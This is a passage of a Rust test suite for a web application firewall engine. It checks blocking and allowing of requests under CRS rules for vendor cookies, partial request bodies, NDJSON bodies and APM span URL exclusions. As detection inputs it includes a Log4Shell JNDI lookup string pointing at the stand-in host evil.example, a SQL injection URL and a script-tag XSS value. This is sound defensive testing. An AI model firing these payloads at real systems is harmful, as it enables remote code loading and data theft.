        assert_eq!(v.action, Action::Block, "{c}: {:?}", tx.findings());
    }
    let (v, tx) = run(
        &p,
        get("/").h("cookie", "anj=dTM7k!M4${jndi:ldap://evil.example/a}"),
    );
    assert_eq!(v.action, Action::Block);
    assert!(has(&tx, "944150").is_some(), "{:?}", tx.findings());
}

#[test]
fn rules_that_read_every_header_read_skipped_vendor_cookie_values() {
    let p = crs_policy(false, |_| {});
    let anj = format!("dTM7k!M4{XSS}");
    assert!(fastwaf_engine::vendor_cookies::skips_value(
        b"anj",
        anj.as_bytes()
    ));
    let (v, tx) = run(&p, get("/").h("cookie", format!("anj={anj}")));
    assert_eq!(v.action, Action::Block);
    let hit = tx
        .findings()
        .iter()
        .find(|f| f.rule.as_deref() == Some("941110"))
        .unwrap_or_else(|| panic!("{:?}", tx.findings()));
    assert_eq!(hit.field.as_deref(), Some("cookie:vendor"));
    assert!(
        hit.match_meta.as_ref().is_none_or(|m| m.snippet.is_none()),
        "a vendor cookie value is never captured"
    );
    let lookup = "dTM7k!M4$%7Bjndi:ldap:%2F%2Fevil.example%2Fa%7D";
    assert!(fastwaf_engine::vendor_cookies::skips_value(
        b"anj",
        lookup.as_bytes()
    ));
    let (v, tx) = run(&p, get("/").h("cookie", format!("anj={lookup}")));
    assert_eq!(v.action, Action::Block);
    assert!(has(&tx, "944150").is_some(), "{:?}", tx.findings());
    let (_, tx) = run(&p, get("/").h("cookie", format!("session={SQLI}")));
    let hits = tx
        .findings()
        .iter()
        .filter(|f| f.rule.as_deref() == Some("942100"))
        .count();
    assert!(hits <= 1, "a rule scores once per request");
}

#[test]
fn cookie_names_in_the_raw_cookie_header_are_not_read_as_markup() {
    let p = crs_policy(false, |_| {});
    let c = "OptanonAlertBoxClosed=2024-10-08T20:27:57.736Z; OneTrustPrevious=isIABGlobal=false&datestamp=Wed; onePageCheckout=1";
    let (v, tx) = run(&p, get("/").h("cookie", c));
    assert_eq!(v.action, Action::Allow, "{:?}", tx.findings());
}

fn run_partial(p: &Arc<CompiledPolicy>, r: R) -> (Verdict, Transaction) {
    let mut headers = HeaderList::new();
    for (n, v) in &r.headers {
        headers.push(n.clone(), v.clone());
    }
    let head = RequestHead {
        method: r.method.as_bytes(),
        path_and_query: r.path.as_bytes(),
        authority: b"shop.example.com",
        scheme: b"https",
        headers: &headers,
        client_ip: Some("203.0.113.9".parse().unwrap()),
        gateway_request_id: None,
        trace_parent: None,
        end_of_stream: false,
    };
    let mut tx = Transaction::new(
        p.clone(),
        TxMeta {
            request_id: RequestId::parse(b"body-partial").unwrap(),
            adapter: AdapterKind::ExtProc,
            gateway: GatewayKind::EnvoyGateway,
            started: Instant::now(),
        },
    );
    let step = tx.on_request_headers(&head);
    assert!(matches!(step, Step::NeedBody));
    let Step::Done(v) = tx.on_request_body(BodyChunk {
        data: r.body.as_deref().unwrap_or(&[]),
        end_of_stream: false,
        last_delivery: true,
    }) else {
        panic!("no verdict")
    };
    (v, tx)
}

fn without_length(mut r: R) -> R {
    r.headers.retain(|(n, _)| n != "content-length");
    r
}

#[test]
fn a_last_delivery_without_end_of_stream_is_inspected_before_the_oversize_action() {
    let benign = r#"{"note":"hello"}"#;
    let attack = format!(r#"{{"note":"{SQLI}"}}"#);
    for action in [
        fastwaf_ir::OversizeAction::Block,
        fastwaf_ir::OversizeAction::AllowUninspected,
    ] {
        let p = crs_policy(false, |ir| ir.body.oversize_action = action);
        let (v, tx) = run_partial(&p, post("/notes", "application/json", benign));
        assert_eq!(
            v.action,
            Action::Allow,
            "{action:?}: content-length complete"
        );
        assert!(!tx.body_uninspected());
        let (v, _) = run_partial(&p, post("/notes", "application/json", &attack));
        assert_eq!(
            (v.action, v.reason),
            (Action::Block, Reason::SignatureScore),
            "{action:?}: content-length complete"
        );
        let (v, tx) = run_partial(
            &p,
            without_length(post("/notes", "application/json", &attack)),
        );
        assert_eq!(
            (v.action, v.reason),
            (Action::Block, Reason::SignatureScore),
            "{action:?}: no content-length"
        );
        assert!(has(&tx, "942100").is_some() || signature_hit(&tx));
        let cut = &attack[..attack.len() - 3];
        let (v, _) = run_partial(&p, without_length(post("/notes", "application/json", cut)));
        assert_eq!(
            (v.action, v.reason),
            (Action::Block, Reason::SignatureScore),
            "{action:?}: a cut document is still scanned"
        );
        let (v, tx) = run_partial(
            &p,
            without_length(post("/notes", "application/json", benign)),
        );
        let cut = &benign[..benign.len() - 3];
        let (vc, txc) = run_partial(&p, without_length(post("/notes", "application/json", cut)));
        match action {
            fastwaf_ir::OversizeAction::Block => {
                assert_eq!((v.action, v.status), (Action::Block, 413));
                assert_eq!(tx.detail(), Some("body.partial"));
                assert_eq!((vc.action, vc.status), (Action::Block, 413));
            }
            fastwaf_ir::OversizeAction::AllowUninspected => {
                assert_eq!(v.action, Action::Log);
                assert!(tx.body_uninspected());
                assert_eq!(vc.action, Action::Log, "a cut document is no parse error");
                assert!(txc.body_uninspected());
            }
        }
    }
}

#[test]
fn a_body_the_headers_announce_but_the_gateway_does_not_send_is_flagged() {
    let p = crs_policy(false, |_| {});
    let announced = |r: R| R { body: None, ..r };
    for r in [
        announced(post("/comments", "application/json", r#"{"q":"hello"}"#)),
        announced(get("/comments").h("transfer-encoding", "chunked")),
    ] {
        let (v, tx) = run(&p, r);
        assert_eq!(v.action, Action::Log);
        assert_eq!(tx.detail(), Some(fastwaf_engine::BODY_NOT_DELIVERED));
        assert!(tx.body_uninspected());
    }
    let (v, tx) = run(&p, announced(post("/comments", "application/json", "")));
    assert_eq!(v.action, Action::Allow);
    assert_eq!(tx.detail(), None);
    let (v, tx) = run(&p, get("/comments"));
    assert_eq!(v.action, Action::Allow);
    assert_eq!(tx.detail(), None);
    let (v, _) = run(
        &p,
        announced(post(
            &format!("/comments?{}", form(SQLI)),
            "application/json",
            "{}",
        )),
    );
    assert_eq!(v.action, Action::Block, "the head is still inspected");
}

const APM_METADATA: &str = r#"{"metadata":{"service":{"name":"webstore","agent":{"name":"rum-js","version":"5.16.0"},"language":{"name":"javascript"}}}}"#;
const APM_TRANSACTION: &str = r#"{"transaction":{"id":"49aae7c2f3b021e7","trace_id":"bcfbc7ed4ef8a1f73ef969191ce2a6b5","name":"Click - a","type":"user-interaction","duration":2061,"context":{"custom":{"classes":"list-block__link"},"page":{"referer":"https://www.google.com/","url":"https://shop.example.com/"}},"sampled":true}}"#;

fn apm_span(url: &str) -> String {
    format!(
        r#"{{"span":{{"id":"9cdf2a002b7ace5b","transaction_id":"49aae7c2f3b021e7","name":"GET {url}","type":"external","subtype":"http","start":49,"duration":18,"context":{{"http":{{"method":"GET","url":"{url}","status_code":200}},"destination":{{"address":"cdn.example.com"}}}},"outcome":"success"}}}}"#
    )
}

fn apm_lines(span_url: &str) -> Vec<String> {
    vec![
        APM_METADATA.to_owned(),
        APM_TRANSACTION.to_owned(),
        apm_span(span_url),
    ]
}

fn ndjson_body(lines: &[String]) -> String {
    format!("{}\n", lines.join("\n"))
}

fn json_array_body(lines: &[String]) -> String {
    format!("[{}]", lines.join(","))
}

fn finding_keys(tx: &Transaction) -> Vec<(String, String, u32)> {
    let mut out: Vec<_> = tx
        .findings()
        .iter()
        .filter(|f| f.score > 0)
        .map(|f| {
            (
                f.rule.clone().unwrap_or_default(),
                f.field.clone().unwrap_or_default(),
                f.score,
            )
        })
        .collect();
    out.sort();
    out
}

#[test]
fn ndjson_content_types_are_allowed_by_default() {
    let p = crs_policy(false, |_| {});
    for ct in [
        "application/x-ndjson",
        "application/ndjson",
        "application/jsonl",
        "application/x-ndjson; charset=utf-8",
    ] {
        let (v, tx) = run(&p, post("/logs", ct, "{\"a\":1}\n{\"a\":2}\n"));
        assert_eq!(has(&tx, "body.contentTypeNotAllowed"), None, "{ct}");
        assert_eq!(v.action, Action::Allow, "{ct}");
        assert!(tx.findings().is_empty(), "{ct}: {:?}", tx.findings());
    }
    let p = crs_policy(false, strict);
    let (v, _) = run(&p, post("/logs", "application/x-ndjson", "{\"a\":1}\n"));
    assert_eq!(v.action, Action::Allow, "strict parsing accepts NDJSON");

    let p = crs_policy(false, |ir| {
        ir.body.allowed_content_types = vec!["application/json".into()];
    });
    let (_, tx) = run(&p, post("/logs", "application/x-ndjson", "{\"a\":1}\n"));
    assert_eq!(
        has(&tx, "body.contentTypeNotAllowed"),
        Some(3),
        "a policy list replaces the built-in one"
    );
}

#[test]
fn ndjson_attack_is_still_blocked_with_the_default_content_types() {
    let p = crs_policy(false, |_| {});
    for ct in [
        "application/x-ndjson",
        "application/ndjson",
        "application/jsonl",
    ] {
        let body = format!("{{\"a\":1}}\n{{\"q\":\"{SQLI}\"}}\n");
        let (v, tx) = run(&p, post("/logs", ct, &body));
        assert_eq!(
            (v.action, v.reason),
            (Action::Block, Reason::SignatureScore),
            "{ct}"
        );
        let fields = body_signature_fields(&tx);
        assert!(
            !fields.is_empty() && fields.iter().all(|f| f == "/1/q"),
            "{ct}: {fields:?}"
        );
    }
}

#[test]
fn ndjson_lines_score_like_the_same_document_as_a_json_array() {
    let p = crs_policy(false, |_| {});
    for (what, url) in [
        ("clean", "https://cdn.example.com/lib.js?v=3"),
        (
            "url ending in a question mark",
            "https://api.example.com/jsdata?",
        ),
        (
            "sql injection in a url",
            "https://api.example.com/x?id=1%27%20UNION%20SELECT%20password%20FROM%20users--",
        ),
        (
            "markup in a url",
            "https://api.example.com/x?q=<script>alert(1)</script>",
        ),
    ] {
        let lines = apm_lines(url);
        let (vn, nd) = run(
            &p,
            post(
                "/intake/v2/rum/events",
                "application/x-ndjson",
                ndjson_body(&lines),
            ),
        );
        let (vj, js) = run(
            &p,
            post(
                "/intake/v2/rum/events",
                "application/json",
                json_array_body(&lines),
            ),
        );
        assert_eq!(finding_keys(&nd), finding_keys(&js), "{what}");
        assert_eq!((vn.action, vn.reason), (vj.action, vj.reason), "{what}");
    }
    let lines = apm_lines("https://api.example.com/jsdata?");
    let (v, tx) = run(
        &p,
        post(
            "/intake/v2/rum/events",
            "application/x-ndjson",
            ndjson_body(&lines),
        ),
    );
    assert_eq!(v.action, Action::Block);
    assert_eq!(
        finding_keys(&tx),
        [(
            "931120".to_owned(),
            "/2/span/context/http/url".to_owned(),
            5
        )],
        "rule 931120 reads the URL value the span carries, as in a JSON body"
    );
}

#[test]
fn apm_payload_is_not_scanned_as_one_string() {
    let p = crs_policy(false, |_| {});
    let body = ndjson_body(&apm_lines("https://api.example.com/jsdata?"));
    let (v, tx) = run(&p, post("/intake/v2/rum/events", "text/plain", &body));
    assert_eq!(v.action, Action::Allow, "{:?}", tx.findings());
    let (v, _) = run(
        &p,
        post("/intake/v2/rum/events", "application/x-ndjson", &body),
    );
    assert_eq!(
        v.action,
        Action::Block,
        "per-value scanning sees the URL value alone"
    );
}

fn apm_exclusion(fields: &[&str]) -> fastwaf_ir::ExclusionIr {
    fastwaf_ir::ExclusionIr {
        name: "apm-span-url".into(),
        comment: "APM RUM span URLs end in a question mark".into(),
        rule_ids: vec!["931120".into()],
        tags: vec![],
        operations: vec![],
        paths: vec!["/intake/v2/rum/events".into()],
        fields: fields.iter().map(|f| (*f).to_owned()).collect(),
    }
}

#[test]
fn apm_span_url_exclusion_with_the_array_wildcard_covers_every_line() {
    let p = crs_policy(false, |ir| {
        ir.exclusions
            .push(apm_exclusion(&["/body/*/span/context/http/url"]));
    });
    let mut lines = apm_lines("https://cdn.example.com/lib.js?v=3");
    lines.push(apm_span("https://cas.example.com/jsdata?"));
    let (v, tx) = run(
        &p,
        post(
            "/intake/v2/rum/events",
            "application/x-ndjson",
            ndjson_body(&lines),
        ),
    );
    assert_ne!(v.action, Action::Block, "{:?}", tx.findings());
    let hits: Vec<_> = tx
        .findings()
        .iter()
        .filter(|f| f.rule.as_deref() == Some("931120"))
        .collect();
    assert_eq!(hits.len(), 1, "{:?}", tx.findings());
    assert_eq!(hits[0].field.as_deref(), Some("/3/span/context/http/url"));
    assert!(hits[0].excluded_by.is_some());

    let exact = crs_policy(false, |ir| {
        ir.exclusions
            .push(apm_exclusion(&["/body/2/span/context/http/url"]));
    });
    let (v, _) = run(
        &exact,
        post(
            "/intake/v2/rum/events",
            "application/x-ndjson",
            ndjson_body(&lines),
        ),
    );
    assert_eq!(
        v.action,
        Action::Block,
        "an exact index covers one line only"
    );

    let (v, _) = run(
        &p,
        post(
            "/intake/v2/rum/events",
            "application/json",
            json_array_body(&lines),
        ),
    );
    assert_ne!(
        v.action,
        Action::Block,
        "the same exclusion covers a JSON array body"
    );
}

#[test]
fn apm_span_url_exclusion_does_not_open_other_fields_or_rules() {
    let p = crs_policy(false, |ir| {
        ir.exclusions
            .push(apm_exclusion(&["/body/*/span/context/http/url"]));
    });
    let mut lines = apm_lines("https://api.example.com/jsdata?");
    let (v, _) = run(
        &p,
        post(
            "/intake/v2/rum/events",
            "application/x-ndjson",
            ndjson_body(&lines),
        ),
    );
    assert_ne!(v.action, Action::Block);

    let mut other = lines.clone();
    other[1] = APM_TRANSACTION.replace("https://shop.example.com/", "https://shop.example.com/x?");
    let (v, tx) = run(
        &p,
        post(
            "/intake/v2/rum/events",
            "application/x-ndjson",
            ndjson_body(&other),
        ),
    );
    assert_eq!(
        v.action,
        Action::Block,
        "931120 on another member is not excluded"
    );
    assert_eq!(
        finding_keys(&tx),
        [(
            "931120".to_owned(),
            "/1/transaction/context/page/url".to_owned(),
            5
        )]
    );

    lines[2] = apm_span(&format!(
        "https://api.example.com/x?id={}",
        "1%27%20UNION%20SELECT%20password%20FROM%20users--"
    ));
    let (v, _) = run(
        &p,
        post(
            "/intake/v2/rum/events",
            "application/x-ndjson",
            ndjson_body(&lines),
        ),
    );
    assert_eq!(
        v.action,
        Action::Block,
        "other rules on the excluded member still apply"
    );
}
